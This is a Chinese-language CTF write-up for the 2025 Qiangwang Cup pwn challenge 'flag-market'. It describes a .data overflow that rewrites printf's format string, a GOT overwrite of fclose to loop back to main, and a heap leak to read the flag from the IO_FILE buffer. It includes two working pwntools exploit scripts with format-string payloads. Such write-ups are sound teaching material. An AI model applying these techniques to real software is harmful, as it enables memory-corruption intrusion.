---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: flag-market
方向: Pwn
来源: https://cn-sec.com/archives/4597169.html, https://cn-sec.com/archives/4597026.html, https://iyheart.github.io/2025/11/26/CTFblog/write_up系列blog/2025年/2025-强网杯S9-wp, https://blog.wm-team.cn/index.php/archives/87/, https://nazrin.blog/2025/10/21/qwb-2025-pwn/
抓取时间: 2026-12-13
完整度: 完整
---

# flag-market / Pwn

## 题面
> flag市场，童叟无欺

## 分析

### 1. 程序行为
程序打开 flag 文件读到栈上，然后「打印」——但遇到 `{` 就截停（只打印到 `flag`）。所以直接走这个功能拿不到完整 flag。

### 2. 漏洞：`scanf("%s", oflag)` 溢出到 .data
```c
__isoc99_scanf("%s", oflag);
```
`oflag` 在 `.data` 上，**无长度限制**，可以溢出到相邻的 `.data` 数据。而 `.data` 里正好存着 `printf` 用的格式串（`"2.exit"` 之类菜单文本）—— 溢出就能**改写 printf 的 format 串**，把程序变成一个可控的格式化字符串漏洞。

### 3. 进阶：改 GOT 实现「无限次」利用
只有一次 `scanf` 溢出机会不够用。做法：
1. 用格式化字符串把 `fclose` 的 GOT 改成 `main`（未调用过的 GOT 只需改低位）→ 程序回到 main，可再次利用；
2. flag 不在栈上（出错时 `v9` 被清零），而是**残留在堆上**（IO_FILE 结构体的缓冲区里）；
3. 泄堆地址：栈上有堆指针，`printf` 时 `rsp` 位置让它成为第 9 个参数 → `%9$p`；
4. 同一次溢出里同时放 `%9$p%12$s`：先泄堆，再用 `%12$s` 读任意地址。`%12$s` 指向的栈位要**先填一个合法地址**避免崩溃，泄完再改成 `flag_addr`；
5. `flag_addr = heap_addr + 0x1e0`。

### 4. exp 流程（iyheart 版，最干净）
```python
offset = 0x4041C0 - 0x4040C0
p.sendline(b'a' * offset + b'%9$p%12$s')     # 一次溢出里泄堆+准备任意读
p.sendline(b'1'); p.sendline(p64(0x4040C0))  # 把 %12$s 的目标填成合法地址(自身附近)
heap_addr = int(p.recvline(), 16)            # %9$p 泄出的堆地址
flag_addr = heap_addr + 0x1E0
p.sendline(b'1'); p.sendline(p64(flag_addr)) # 改成 flag 所在堆地址
# 再触发打印 -> %12$s 把堆上的 flag 打出来
```

### 5. SAINTSEC 版（改 fclose GOT 版）
```python
p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", b"255")
payload = b"A" * 0x100 + b"%5019c%12$hn%9$p~"     # 0x13a7 -> main 低 2 字节
p.sendlineafter(b"please report:", payload)
p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", p64(elf.got["fclose"]))
p.recvuntil(b"0x"); heap = int(p.recvuntil(b"~", drop=True), 16) + 0x1e0
p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", b"255")
p.sendlineafter(b"please report:", b"A" * 0x100 + b"%12$s")
p.sendlineafter(b"2.exit", b"1")
p.sendlineafter(b"how much you want to pay?", p64(heap))
p.interactive()
```
其中 `%5019c` 用于把 `%12$hn` 写入的值凑到 `0x13a7`（main 地址低 2 字节）。

### 6. 为什么 flag 在堆上
flag 是通过 `fopen` + `fgets`/`fread` 读的，**IO_FILE 的缓冲区**（默认 4KB/8KB）分配在堆上。即使后面 `v9` 清零、栈上内容被覆盖，堆里那份仍留着 —— 这就是「flag 不在栈上」的原因。

## 脚本
`exp.py`（iyheart 版）、`exp_saintsec.py`（SAINTSEC 版，改 fclose GOT）。

## flag
公开题解未给出 flag 明文。

## 备注
- W&M 的 WP 把本题概括为「bss 溢出改 printf 格式串（两次格串改 exit→main，再改 printf→system）」，即还有一条「把 printf 改成 system」的收尾路线。
- Polaris 与 NázrinKacsa 也解出本题，细节一致。
